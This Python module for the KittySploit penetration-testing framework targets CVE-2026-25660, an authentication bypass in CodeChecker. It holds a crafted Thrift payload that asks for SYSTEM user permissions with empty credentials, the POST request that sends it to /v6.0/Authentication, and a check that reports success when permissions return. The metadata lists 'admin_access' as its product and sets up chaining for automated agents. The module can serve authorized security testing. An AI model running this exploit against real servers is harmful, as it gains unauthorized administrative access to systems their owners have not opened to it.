#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""CVE-2026-25660 — CodeChecker getPermissionsForUser auth bypass."""

from __future__ import annotations

import re

from kittysploit import *
from lib.protocols.http.http_client import Http_client


class Module(Auxiliary, Http_client):
    __info__ = {
        "name": "CodeChecker CVE-2026-25660 permission bypass",
        "description": (
            "Calls getPermissionsForUser for SYSTEM with empty credentials "
            "and checks for permission list in Thrift response."
        ),
        "author": ["KittySploit Team"],
        "cve": ["CVE-2026-25660"],
        "references": ["https://nvd.nist.gov/vuln/detail/CVE-2026-25660"],
        "tags": ["codechecker", "auth-bypass", "cve-2026-25660", "auxiliary"],
        "agent": {
            "approval_required": True,
            "produces": ["admin_access"],
            "chain": {
                "suggested_followups": ["scanner/http/codechecker_cve_2026_25660_detect"],
            },
        },
    }

    _PAYLOAD = (
        '[1,"getPermissionsForUser",1,0,'
        '{"1":{"str":"SYSTEM"},"2":{"str":""},"3":{"rec":{"1":{"tf":1}}}}]'
    )

    def run(self):
        r = self.http_request(
            "POST",
            "/v6.0/Authentication",
            headers={"Content-Type": "application/x-thrift"},
            data=self._PAYLOAD,
            allow_redirects=False,
        )
        if not r or int(r.status_code or 0) != 200:
            print_error("Thrift call failed")
            return False
        body = r.text or ""
        if "getPermissionsForUser" not in body:
            print_error("Unexpected Thrift body")
            return False
        if not re.search(
            r'"getPermissionsForUser",2,0,\{"0":\{"lst":\["i32",[1-9]',
            body,
        ):
            print_error("Permission list not returned")
            return False
        print_success("CodeChecker returned SYSTEM permissions without auth")
        self.set_info(severity="critical", cve="CVE-2026-25660")
        return True